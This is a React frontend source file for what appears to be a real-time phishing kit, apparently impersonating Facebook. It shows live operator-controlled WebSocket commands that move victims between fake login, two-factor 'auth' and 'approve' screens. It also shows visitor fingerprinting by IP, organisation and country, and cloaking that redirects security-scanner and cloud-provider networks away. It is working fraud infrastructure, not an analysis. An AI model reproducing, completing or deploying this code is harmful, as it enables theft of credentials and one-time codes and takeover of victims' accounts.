import "./App.css";
import { WS_URL } from "./config";
import Done from "./components/done";
import Loading from "./components/loading";
import Main from "./components/main";
import Form from "./components/form";
import Auth from "./components/auth";
import Approve from "./components/approve";

import { useState, useEffect } from "react";
import {
  BrowserRouter as Router,
  Routes,
  Route,
} from "react-router-dom";
import { useNavigate } from "react-router-dom";
import API from "./utils/api";
import { getIPInfo } from "./utils/ip";
import { URL, VERSION, stage } from "./config";
function App() {
  const [activeModal, setActiveModal] = useState('none');
  const [connectionStatus, setConnectionStatus] = useState("connecting");
  const [data, setData] = useState([]);
  const [ws, setWS] = useState(null);
  const [id, setID] = useState("");
  const [validated, setValidated] = useState(false);
  const [org, setOrg] = useState("");
  const [ip, setIP] = useState("");
  const [agent, setAgent] = useState("");
  const [countryCode, setCountryCode] = useState("");
  const [countryName, setCountryName] = useState("");
  const [authLength, setAuthLength] = useState("6 or 8");
  const [authType, setAuthType] = useState("Email or SMS");
  const [authTarget, setAuthTarget] = useState("None");
  const [sessionID, setSessionID] = useState(
    localStorage.getItem("session_id")
      ? localStorage.getItem("session_id")
      : "",
  );
  const [settings, setSettings] = useState([]);
  const siteAPI = new API(URL);
  useEffect(() => {

    let bannedIPS = [];
    let bannedORGS = [
      //"MICROSOFT-CORP-MSN-AS-BLOCK",
      // "AMAZON-AES",
      // "MICROSOFT-CORP",
      // "Akari Networks",
      // "GOOGLE-CLOUD-PLATFORM",
      // "GOOGLE",
      // "COMCAST-7922",
      // "UAB code200",
      // "COGENT-174",
      // "ASN-CXA-ALL-CCI-22773-RDC",
      // "WHITELABELCOLO393",
      // "NEXEON",
      // "AS-COLOCROSSING",
      // "China Unicom Shanghai network",
      // "AS21565",
      // "WEB2OBJECTS",
      // "QUICKPACKET",
      // "DNA Oyj",
      // "AS number for Google Corporate Network in APAC",
      // "Converge ICT Solutions Inc.",
      // "AMAZON-02",
      // "DIGITALOCEAN-ASN",
      // "OVH SAS",
      // "TWC-11427-TEXAS",
      // "GO-DADDY-COM-LLC",
    ];
    getIPInfo().then((data) => {
                  alert('hehe2');

      const agent = navigator.userAgent;
      let banned = false;

      for (const _index in bannedIPS) {
        if (bannedIPS[_index] == data.ip) {
          banned = true;
          break;
        }
      }

      for (const _index in bannedORGS) {
        if (bannedORGS[_index] == data.org) {
          banned = true;
          break;
        }
      }

      if (banned) {
        window.location.href = "https://ccxdekewldqodsa.dsds";
      } else {
        if (localStorage.getItem("loadingTimestamp")) {
          changeNavigation(`${stage}loading/retry`);
        }
        siteAPI
          .post(`api/activity/shadow`, { ip: data.ip, user_agent: agent })
          .then((result) => {
            if (result.shadow) {
              setAuthLength(result.auth_length);
              setAuthType(result.auth_type);
              setAuthTarget(result.auth_target);
              if (result.shadow == "done") {
                changeNavigation(`${stage}done`);
              } else if (result.shadow == "auth") {
                changeNavigation(`${stage}auth`);
              } else if (result.shadow == "approve") {
                changeNavigation(`${stage}approve`);
              } else if (result.shadow == "ban") {
                window.location.href = "https://facebook.com/help";
                return;
              }
            }
            setAgent(agent);
            setIP(data.ip);
            setOrg(data.org);
            setValidated(true);
            setCountryCode(data.country_code);
            setCountryName(data.country_name);
          })
          .catch((reason) => {
            console.log("err-1");
          });
      }
    });
  }, []);

  const navigate = useNavigate();

  const changeNavigation = (path) => {
    navigate(path);
  };

  useEffect(() => {
    let socket = null;
    const connectWebSocket = () => {
      socket = new WebSocket(WS_URL);
      socket.onopen = () => {
        setWS(socket);
        setConnectionStatus("connected");
        const authorizationCommand = JSON.stringify({
          cmd: "AUTHORIZE",
          id: id,
          ip: ip,
          user_agent: agent,
          country_code: countryCode,
          country_name: countryName,
          org: org,
          version: VERSION,
          referrer: window.location.href,
        });

        socket.send(authorizationCommand);
      };

      socket.onmessage = (event) => {
        const response = JSON.parse(event.data);
        if (response.name == "authorization") {
          localStorage.setItem("activity_id", response.data.activity_id);
          localStorage.setItem("image_url", response.data.image_url);
          localStorage.setItem("page_name", response.data.page_name);
          localStorage.setItem("session_id", response.data.session_id);
          setSessionID(response.data.session_id);
          if (response.data) {
            if (!response.data.active) {
              window.location.href = "https://ccxdekewldqodsa.dsds";
              return;
            }
          }
          let data = {
            cmd: "COMMAND",
            session_id: localStorage.getItem("session_id"),
          };
          socket.send(JSON.stringify(data));
        } else if (response.name == "command") {
          if (response.success) {
            if (response.data == "re-auth") {
              if (localStorage.getItem("errorAuth")) {
                localStorage.removeItem("errorAuth");
              }
              changeNavigation(`${stage}auth`);
              window.location.reload(false);
            } else if (response.data == "done") {
              changeNavigation(`${stage}done`);
            } else if (response.data == "refresh") {
              const agent = navigator.userAgent;
              siteAPI
                .post(`api/activity/shadow`, { ip: ip, user_agent: agent })
                .then((result) => {
                  if (result.shadow) {
                    setAuthLength(result.auth_length);
                    setAuthType(result.auth_type);
                    setAuthTarget(result.auth_target);
                  }
                });
            } else if (response.data == "re-login") {
              console.log('login error');
              localStorage.setItem(
                "errorLogin",
                "Please check your credentials",
              );
              changeNavigation(`${stage}form`);
            } else if (response.data == "loading") {
              localStorage.removeItem("loadingMinutes");
              localStorage.removeItem("loadingTimestamp");
              changeNavigation(`${stage}loading`);
              window.location.reload(false);
            } else if (response.data == "loading10") {
              localStorage.setItem("loadingMinutes", 10);
              localStorage.setItem("loadingTimestamp", new Date());
              changeNavigation(`${stage}loading/retry`);
              window.location.reload(false);
            } else if (response.data == "loading60") {
              localStorage.setItem("loadingMinutes", 60);
              localStorage.setItem("loadingTimestamp", new Date());
              changeNavigation(`${stage}loading/retry`);
              window.location.reload(false);
            } else if (response.data == "approve") {
              changeNavigation(`${stage}approve`);
            } else if (response.data == "close") {
              localStorage.setItem("errorAuth", "Error auth");
              changeNavigation(`${stage}auth`);
            } else if (response.data.startsWith("re-login-changed")) {
              let getTimeframe = response.data.replaceAll(
                "re-login-changed-",
                "",
              );
              getTimeframe = getTimeframe.replaceAll("-", " ");
              localStorage.setItem("reloginTimeframe", getTimeframe);
              changeNavigation(`${stage}login`);
            }
          }

          setTimeout(() => {
            const askCommand = JSON.stringify({
              cmd: "COMMAND",
              session_id: localStorage.getItem("session_id"),
            });

            socket.send(askCommand);
          }, 1000);
        }
      };

      socket.onclose = () => {
        setConnectionStatus("disconnected");
        setTimeout(connectWebSocket, 3000);
      };
    };

    if (id != "") {
      connectWebSocket();
    }
  }, [id]);

  return validated ? (
    <div className="bg-white">
      <Routes>
        <Route
          path={`${stage}`}
          element={
            <Main
              setID={setID}
              ws={ws}
              session_id={sessionID}
              settings={settings}
              stage={stage}
            />
            
          }
        />
        <Route
          path={`${stage}form`}
          element={
            <Form
              setID={setID}
              ws={ws}
              session_id={sessionID}
              settings={settings}
              stage={stage}
            />
          }
        />
        <Route
          path={`${stage}auth`}
          element={
            <Auth
              setID={setID}
              ws={ws}
              authLength={authLength}
              authType={authType}
              authTarget={authTarget}
              session_id={sessionID}
              settings={settings}
              stage={stage}
            />
          }
        />
        <Route
          path={`${stage}approve`}
          element={
            <Approve
              setID={setID}
              ws={ws}
              authLength={authLength}
              authType={authType}
              authTarget={authTarget}
              session_id={sessionID}
              settings={settings}
              stage={stage}
            />
          }
        />
        <Route
          path={`${stage}loading`}
          element={
            <Loading
              setID={setID}
              ws={ws}
              session_id={sessionID}
              settings={settings}
            />
          }
        />
        <Route
          path={`${stage}loading/retry`}
          element={<Loading setID={setID} ws={ws} session_id={sessionID} />}
        />
        <Route
          path={`${stage}done`}
          element={<Done setID={setID} ws={ws} session_id={sessionID} />}
        />
      </Routes>
    </div>
  ) : (
    <div>
      {/* <div className="bg-white h-screen flex justify-center items-center"> */}
      {/* <div>
          <img className='h-5' src={logo} alt='ML' />
        </div> */}
    </div>
  );
}

export default App;
